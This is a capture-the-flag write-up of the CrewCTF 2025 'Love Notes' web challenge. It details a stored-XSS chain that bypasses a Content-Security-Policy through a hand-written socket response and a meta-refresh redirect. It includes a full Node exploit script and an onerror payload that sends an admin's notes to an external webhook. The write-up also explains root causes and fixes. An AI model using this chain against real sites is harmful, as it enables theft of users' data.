# Love Notes — CrewCTF 2025

## 1. Challenge Info

|               |                                              |
| ------------- | -------------------------------------------- |
| **Event**     | CrewCTF 2025                                 |
| **Category**  | Web                                          |
| **Points**    | 50                                           |
| **Author**    | bubu                                         |
| **URL**       | `https://love-notes.chal.crewc.tf/`          |
| **Flag fmt**  | `crew{...}`                                  |

> *"Write messages to your crush but watch out, some hide secrets and some notes are better left unread."*

The description hints at the mechanic: *some hide secrets* is the admin's note whose title is the
flag, and *some notes are better left unread* is the malicious note the admin is tricked into
opening.

![CrewCTF 2025 "Love Notes" challenge card (Web, 50 points).](2026-06-04-CrewCTF2025-love-notes-assets/challenge-card.png)

## 2. TL;DR

Love Notes is a note-taking app with a **report** button. Reporting a note sends a headless
Chromium bot — logged in as the admin, whose first note's title is the flag — to open the note. The
goal is XSS against the admin: run JavaScript in the admin's session, read the admin's notes, and
send the flag out.

The obstacle is a strict Content-Security-Policy that blocks inline scripts (including event
handlers) and restricts network connections to the same origin, so the usual payloads do not
execute on the dashboard. The exception is one endpoint, `GET /api/notes/:id`, which builds its HTTP
response by hand and writes it directly to the TCP socket with `res.socket.end()`. This bypasses
Express's header handling, so the response is sent without any CSP header — a page where injected
JavaScript runs.

The full chain: store a malicious note, then redirect the admin's browser from the CSP-protected
dashboard to the CSP-free note endpoint using an injected `<meta http-equiv="refresh">` (meta
refresh is not restricted by CSP). On that page an `<img onerror>` handler runs, fetches the admin's
notes from `/api/notes`, and sends the flag to an external webhook.

## 3. Recon — what are we looking at?

The app is a simple note-taking site. The landing page links to **/login** and **/signup**. The
default `admin`/`admin` login doesn't work, so I registered an account to explore.

![The Love Note App landing page, with Login and Sign Up links.](2026-06-04-CrewCTF2025-love-notes-assets/landing.png)

The dashboard is the main page: it lists your notes and has a form to add a note with a **title** and
**content**. Each note has a link to view it and a **report** button.

![Dashboard: a note with its report button, the add-note form, and the "Note reported to the Admin" dialog.](2026-06-04-CrewCTF2025-love-notes-assets/dashboard.png)

The report button is the key feature. Clicking it sends the note's id to `/report`, and the UI says
an admin will review it. This means a bot acts as the admin and can be made to view our content, so
the challenge is about XSS.

The provided source confirms the stack: Express, MongoDB (Mongoose), and a headless-Chromium bot
(`puppeteer-core`), run with Docker Compose. The relevant parts are the report endpoint and the bot:

```js
// app.js — POST /report spawns the admin bot against our note
const admin = await User.findOne().sort({ _id: 1 }).exec();   // admin = first user in the DB
spawn('node', ['bot.js', admin.email, admin.password, noteId], { ... });
```

```js
// bot.js — the admin logs in and opens our note
await page.goto(HOSTNAME + "/dashboard?reviewNote=" + noteId);
```

So reporting a note causes a browser to log in as the admin and open
`/dashboard?reviewNote=<note id>`. Code that executes there runs in the admin's authenticated
session.

The target is in `start.js`: on first boot the app creates a default admin account and gives it a
note whose title is the flag:

```js
// start.js — the flag is a note title belonging to the seeded admin user
const notes = [
  { title: FLAG, content: "My heart's beloved: I am writing you again..." },
  // ...
];
```

The objective is therefore: run JavaScript as the admin, read the admin's notes, and send the
flag's title back to us.

## 4. Attack surface — where does our code need to run?

`GET /api/notes` returns only the logged-in user's notes:

```js
// notes.js — GET /api/notes returns the current user's notes only
const notes = await Note.find({ userId: req.user.userId })...;
```

We can't read the admin's notes from our own account, but if our JavaScript runs in the admin's
browser, `fetch('/api/notes')` returns the admin's notes, including the flag.

**Dead-end #1 — stealing the cookie.** The usual approach is to exfiltrate `document.cookie` and
reuse the admin's session. That doesn't work here: the JWT cookie is set `httpOnly`, so JavaScript
can't read it.

```js
// auth.js — session cookie is httpOnly (also secure, sameSite=strict)
res.cookie('token', token, { sameSite: 'strict', httpOnly: true, secure: true, ... });
```

So we can't extract the session; we have to do the work inside the admin's browser and exfiltrate
the data (the notes JSON) rather than the credentials.

Next, can we inject HTML? Note creation does no sanitization — only type and length (≤ 10 000)
checks:

```js
// notes.js — POST /api/notes: only length/type checks, no HTML sanitization
if (typeof title !== 'string' || title.length > 10000 ||
    typeof content !== 'string' || content.length > 10000) { ... }
```

So a note can contain arbitrary HTML. That HTML is rendered back in two places:

1. The dashboard renders the reported note with `innerHTML`:
   ```js
   // dashboard.js — reviewNote(): note HTML inserted into the DOM
   showNoteDiv.innerHTML = `<h3>Note ID: ${reviewNoteId}</h3><p>${note}</p>`;
   ```
   This is the page the bot opens (`/dashboard?reviewNote=...`), so it is the DOM-XSS sink we reach.

2. The single-note endpoint `GET /api/notes/:id` embeds the title and content into a hand-built HTTP
   response (covered in §6).

The important detail: the bot does not open our note on the raw `/api/notes/:id` endpoint, which
would be straightforward. It opens it inside the dashboard, which is served with a strict
Content-Security-Policy. That CSP is the next obstacle.

## 5. The CSP wall — why the obvious XSS fails

A Content-Security-Policy is an HTTP header that lists which sources of script, style, images, and
network connections a page may use. Anything not on the list is blocked, even if the HTML is already
in the DOM. Every response from this app includes one, set in middleware (`app.js`). With
`HOSTNAME = http://localhost:8000`, the policy is:

```
Content-Security-Policy:
  script-src http://localhost:8000/static/dashboard.js https://js.hcaptcha.com/1/api.js;
  style-src  http://localhost:8000/static/;
  img-src 'none';  connect-src 'self';  media-src 'none';  object-src 'none';
  prefetch-src 'none';  frame-ancestors 'none';  form-action 'self';  frame-src 'none';
```

![DevTools showing the /dashboard response headers, including the full Content-Security-Policy.](2026-06-04-CrewCTF2025-love-notes-assets/response-header.png)

Going through the relevant directives:

| Directive | Value | Effect |
|---|---|---|
| `script-src` | two exact URLs (`dashboard.js`, hcaptcha) | Only those two scripts run. No inline `<script>`, no inline event handlers, no other files — there is no `'unsafe-inline'` and not even `'self'`. |
| `connect-src` | `'self'` | `fetch`/XHR/beacons can only reach the same origin — no exfiltration to an outside server. |
| `img-src` | `'none'` | No images load, which blocks the `new Image().src='//evil/?'+data` beacon. |
| `object-src` / `frame-src` / `frame-ancestors` | `'none'` | No plugins and no frames in or out. |
| `form-action` | `'self'` | Forms can only POST to the same origin. |

The policy blocks two things at once: executing injected code, and — even if execution were possible
— exfiltrating data cross-origin (`connect-src 'self'` plus `img-src 'none'`). The hcaptcha entry is
not useful, since we can't host our own script there.

With the CSP understood, here is why the naive payloads fail on the dashboard.

**Dead-end #2 — a `<script>` tag.** Storing `<script>alert(1)</script>` as content and reporting it
does nothing. This is not a CSP issue: `<script>` elements inserted via `innerHTML` never execute,
regardless of policy. Assigning `innerHTML` is not the same as the browser loading a page.

**Dead-end #3 — `<img onerror>`.** The usual way around the previous rule is an element that runs
JavaScript through an event handler without being a script tag, such as
`<img src=x onerror=alert(1)>`. The `<img>` is inserted, but the browser refuses to run the handler:

```
Refused to execute inline event handler because it violates the following
Content-Security-Policy directive: "script-src http://localhost:8000/static/dashboard.js ...".
```

![Dashboard console: the inline onerror handler blocked by the script-src CSP directive.](2026-06-04-CrewCTF2025-love-notes-assets/CSP-block.png)

The inline `onerror` counts as inline script, and `script-src` has no `'unsafe-inline'`. (`img-src
'none'` would also prevent the image from loading and firing `onerror`.)

On the dashboard there is no way to run injected JavaScript: inline scripts are blocked, the only
allowed scripts are the app's own files, and even successful execution couldn't send data
cross-origin. The next step is to move the admin to a page that is served without this CSP — the
endpoint that builds its response by hand.

## 6. The key insight — `res.socket.end()` bypasses the CSP

The single-note endpoint doesn't render through a template or a normal Express response. It builds
the HTTP response as a plain string and writes it to the connection itself:

```js
// notes.js — GET /api/notes/:id
const note = await Note.findById(noteId);
// ...
// Look mom, I wrote a raw HTTP response all by myself!
// Can I go outside now and play with my friends?
const responseMessage = `HTTP/1.1 200 OK
Date: Sun, 7 Nov 1917 11:26:07 GMT
Last-Modified: the-second-you-blinked
Type: flag-extra-salty, thanks
Length: 1337 bytes of pain
Server: thehackerscrew/1970
Cache-Control: never-ever-cache-this
Allow: pizza, hugs, high-fives
X-CTF-Player-Reminder: drink-water-and-keep-hydrated

${note.title}: ${note.content}

`;
res.socket.end(responseMessage);
```

The comment is the hint. To see why it matters, recall how a response is normally sent.

**How headers normally get sent.** Express runs on top of Node's built-in HTTP server. For each
request, Node hands the handler a *response object*. The security middleware in `app.js` runs on
every request and records headers on that object:

```js
// app.js — runs for every request
res.setHeader('Content-Security-Policy', `...`);
res.setHeader('X-Frame-Options', 'DENY');
// ...
```

`setHeader` doesn't send anything — it just stores the header on the response object. The status
line and the stored headers are written to the client only when the response is *finished* through
one of Node/Express's response methods: `res.send()`, `res.json()`, `res.end()`, `res.redirect()`,
`res.writeHead()`. Those methods serialize the status line, then every recorded header, then the
body. This is the path every other route in the app takes, which is why they all carry the CSP.

**What this handler does instead.** It calls none of those. `res.socket` is the raw network
connection sitting underneath the response object, and `res.socket.end(responseMessage)` writes the
given bytes straight onto that connection and closes it. The response object is skipped entirely, so
the headers it recorded are never serialized. The client receives exactly the bytes typed in the
handler — nothing more:

```
HTTP/1.1 200 OK
Date: Sun, 7 Nov 1917 11:26:07 GMT
...joke headers...

<note title>: <note content>
```

![DevTools showing the /api/notes/:id response headers: the hand-written joke headers, with no Content-Security-Policy or Content-Type.](2026-06-04-CrewCTF2025-love-notes-assets/no-csp-header.png)

Two consequences:

- **No CSP.** None of the security headers (`Content-Security-Policy`, `X-Frame-Options`, …) appear
  in this response, because nothing flushed them. This endpoint is the only place in the app served
  without the policy.
- **Rendered as HTML.** Notice the handcrafted headers include `Type:` and `Length:`, not the real
  `Content-Type`/`Content-Length` — so there is no content type at all. With none provided, the
  browser MIME-sniffs the body, and since it looks like HTML it renders it as an HTML document. The
  body is `title: content`, and both fields are attacker-controlled.

So `GET /api/notes/:id` serves an attacker-controlled HTML page with no CSP. On this page the
restrictions from §5 are gone: inline event handlers run, and `fetch` can reach any origin. (As an
aside, a plain `<script>` tag would also execute here — the dashboard's `innerHTML` blocked it for a
DOM reason, but a normal page load parses and runs it. We'll use `<img onerror>`, which is what the
exploit does.)

One problem remains: the bot never visits this endpoint directly. It only opens
`/dashboard?reviewNote=...`, which *does* carry the CSP. We need to get the admin from that page to
this one — §7.

## 7. The bounce — getting the admin to the CSP-free page

We can run code on `/api/notes/:id`, but the bot only opens `/dashboard?reviewNote=<id>`, which is
served with the CSP. We need something on the dashboard that navigates the admin's tab to the raw
endpoint.

First, what does the dashboard do with a reported note? `reviewNote()` fetches the note and puts its
body into `innerHTML`:

```js
// dashboard.js — reviewNote()
const response = await fetch(`/api/notes/` + reviewNoteId);
const note = await response.text();   // the raw endpoint's body: "title: content"
showNoteDiv.innerHTML = `<h3>Note ID: ${reviewNoteId}</h3><p>${note}</p>`;
```

So whatever we stored as the reported note's title/content ends up in the dashboard DOM. From §5 we
know inline handlers and `<script>` won't run there. But there is one kind of HTML the CSP does not
govern: a meta refresh.

**Meta refresh isn't covered by CSP.** `<meta http-equiv="refresh" content="0; URL=...">` tells the
browser to navigate, and no CSP directive controls it — `form-action` only covers form submissions,
`connect-src` only covers `fetch`/XHR, and navigation itself is unrestricted. Browsers also honor an
`http-equiv="refresh"` meta tag that is inserted into the DOM *after* load, not just one present in
the original `<head>`. So a meta refresh placed into `innerHTML` on the dashboard navigates the
admin's tab despite the CSP.

**Why two notes.** The reported note is the one rendered on the dashboard, and that rendering can't
execute our payload (CSP) — it can only navigate. So the exploit splits the work across two notes:

- **Note A — the redirect note.** Content is a meta refresh pointing at the raw endpoint of Note B:
  `<meta http-equiv="refresh" content="0; URL=http://localhost:8000/api/notes/<note B id>">`. This
  is the note we report. On the dashboard it does nothing but redirect.
- **Note B — the XSS note.** Content is the `<img onerror>` payload. It runs when the browser lands
  on `/api/notes/<note B id>`, which is served without CSP.

A single note can't fill both roles: if we report the XSS note directly, its payload is rendered
through the dashboard's `innerHTML` under CSP and never runs, and the bot never reaches that note's
raw endpoint. Note A exists only to perform the navigation that puts the admin on Note B's CSP-free
page.

The whole flow, end to end:

```
[1] us:   POST /report   noteId = A   (the redirect note)
               |
               v
[2] bot:  logs in as admin, opens   GET /dashboard?reviewNote=A      <-- CSP applies
               |
               |  dashboard.js fetches note A and writes its body into innerHTML;
               |  the injected <meta http-equiv="refresh"> fires a navigation
               v
[3] bot:  GET /api/notes/B                                           <-- NO CSP (raw socket write)
               |
               |  browser renders the body as HTML; the <img onerror> handler runs
               v
[4] bot:  fetch('/api/notes')   ->  admin's own notes, including the flag title
               |
               v
[5] bot:  fetch('https://webhook.site/...?data=' + flag)            <-- flag exfiltrated to us
```

With the navigation solved, the last piece is what the `<img onerror>` does once it runs — reading
the admin's notes and sending the flag out. That's §8.

## 8. Exfiltration — reading the notes and sending the flag

On the raw `/api/notes/B` page there is no CSP, so the `<img onerror>` payload runs. Its job is two
fetches:

```js
// the onerror handler that runs on the CSP-free page
(async () => {
  const res = await fetch("/api/notes");                        // admin's own notes (incl. flag title)
  fetch("https://webhook.site/<your-id>?data=" +
        encodeURIComponent(JSON.stringify(await res.json())));  // send them to a webhook we control
})();
```

Step by step:

1. `fetch("/api/notes")` is a same-origin request made inside the admin's logged-in session. The
   bot is authenticated and the session cookie is sent automatically, so this returns the **admin's**
   notes as JSON — including the note whose title is the flag.
2. The notes are serialized with `JSON.stringify`, made URL-safe with `encodeURIComponent`, and
   appended as a query parameter.
3. `fetch("https://webhook.site/...")` sends that data to an external endpoint we control and watch
   (any request bin works).

**Why the §5 restrictions don't apply.** We are on the raw endpoint, which carries no CSP at all, so
`connect-src 'self'` is not enforced and the cross-origin request to `webhook.site` goes through.
(The `/api/notes` request is same-origin anyway; it's the request to our webhook that needed the
missing policy.)

**Why `sameSite=strict` doesn't get in the way.** The cookie is `sameSite=strict`, but every request
in the chain is first-party, within the app's own origin (`localhost:8000`) — the bot navigates
inside the site and the `/api/notes` fetch is same-origin. The cookie is sent normally, so the
request runs as the admin.

The `<img>` itself only needs a load that fails so the handler fires. The exact way this payload is
packaged into a stored note — split across the note's title and content — is shown in the full
script in §9.

![webhook.site receiving the exfiltrated notes JSON, including the flag in the title.](2026-06-04-CrewCTF2025-love-notes-assets/webhook.png)


## 9. Full exploit

Putting §6–§8 together, the exploit script registers an account, creates the two notes (the XSS note
first, so the redirect note can reference its id), and reports the redirect note. It runs with
plain `fetch` in Node, so it manages the session cookie by hand. (Status logging from the original
is omitted here for brevity.)

```js
const url = "http://localhost:8000";   // target origin — use the challenge URL for the remote instance
const email = "attack";
const password = "attack";

(async () => {
  // 1) Register a normal account.
  await fetch(`${url}/api/auth/register`, {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: new URLSearchParams({ email, password }),
  });

  // 2) Log in and capture the session cookie (no browser here, so we forward it manually).
  const login = await fetch(`${url}/api/auth/login`, {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: new URLSearchParams({ email, password }),
    redirect: "manual",
  });
  const cookie = login.headers.getSetCookie()[0];

  // 3) Note B — the XSS note. Its raw-endpoint body becomes:  <div>: </div><img ...>
  const payload1 = `<div>`;
  const payload2 = `</div><img src="" onerror='(async () => {` +
    `const res = await fetch("/api/notes");` +
    `fetch("https://webhook.site/<your-id>?data="+encodeURIComponent(JSON.stringify(await res.json())));` +
    `})();' >`;
  const xss = await fetch(`${url}/api/notes`, {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded", Cookie: cookie },
    body: new URLSearchParams({ title: payload1, content: payload2 }),
  });
  const xss_noteId = (await xss.json()).id;

  // 4) Note A — the redirect note. Meta refresh -> Note B's CSP-free raw endpoint.
  const redirect = await fetch(`${url}/api/notes`, {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded", Cookie: cookie },
    body: new URLSearchParams({
      title: "Redirect Note",
      content: `<meta http-equiv="refresh" content="0; URL=${url}/api/notes/${xss_noteId}" />`,
    }),
  });
  const redirect_noteId = (await redirect.json()).id;

  // 5) Report Note A. The admin bot opens it on the dashboard and the chain from §7 runs.
  await fetch(`${url}/report`, {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded", Cookie: cookie },
    body: new URLSearchParams({ noteId: redirect_noteId }),
  });
})();
```

A few details worth calling out:

- **Steps 1–2** just get an authenticated session as an ordinary user, which is all we need to
  create notes.
- **Step 3 — the payload packaging.** The raw endpoint emits `` `${title}: ${content}` ``. We control
  `title` and `content` completely; the only text we can't control is the literal `": "` the server
  splices between them. Setting `title = "<div>"` and starting `content` with `</div>` turns that
  separator into `<div>: </div>` — a harmless, closed element — so the `<img>` that follows parses
  cleanly. The `<img>` has an empty `src`, which fails to load and fires `onerror`, and on the
  CSP-free page that handler executes.
- **Step 4 — ordering and the URL.** Note A is created after Note B because its meta refresh embeds
  Note B's id. The refresh target is absolute and must match the target origin; against the remote
  instance, point it (and `url`, and the webhook) at the real host, or use a relative
  `URL=/api/notes/<id>`.
- **Step 5** reports Note A. From there the flow is exactly the diagram in §7: the bot opens
  `/dashboard?reviewNote=A`, the meta refresh sends it to `/api/notes/B`, and the `<img onerror>`
  reads the admin's notes and posts them to the webhook.

Swap `<your-id>` for your own request bin before running.

## 10. Flag & takeaways

Reporting the redirect note triggers the chain, and the webhook receives the admin's notes. The flag
is the title of the first one:

```
crew{...}
```
*(flag not recorded — the challenge is long over)*

**Root cause.** The app sets a strict CSP and other security headers in global middleware, but the
`GET /api/notes/:id` handler writes its response with `res.socket.end()`, straight to the socket.
That bypasses the framework's response path, so none of those headers are sent on that route. The
result is a single endpoint that (a) carries no CSP, (b) sends no `Content-Type`, so the browser
renders the reflected note content as HTML, and (c) reflects unsanitized user input. The strict CSP
protected every page except the one that handled attacker-controlled content.

**How to fix it.**

- Don't bypass the framework — return the note through a normal response (`res.json`/`res.send`) so
  the security headers actually apply.
- Serve note content as data, not markup: set `Content-Type: text/plain` (or JSON) and
  `X-Content-Type-Options: nosniff` so the browser won't sniff and render it as HTML.
- Encode or sanitize note content on output, and render it on the dashboard with `textContent`
  instead of `innerHTML`.
- Any one of these breaks the chain; the endpoint is dangerous only because all of them are missing
  at once.

**Lessons.**

- Security headers are only as strong as their coverage. One hand-rolled response left the entire
  CSP moot — a policy that isn't on *every* response isn't really enforced.
- CSP is a backstop, not a replacement for output encoding. The real bug is reflecting unsanitized
  input as HTML; CSP would only have contained it.
- `innerHTML` + `<script>` failing is a DOM rule, not a CSP rule — worth keeping the two failure
  modes straight when a payload doesn't fire.
- Meta refresh is a useful navigation primitive under CSP: no directive governs it, and it works
  even when injected after page load.
- `httpOnly` stops cookie theft but not data exfiltration. With code running as the victim, reading
  and shipping out the data is just as effective as stealing the session.

Thanks to **bubu** for the challenge.
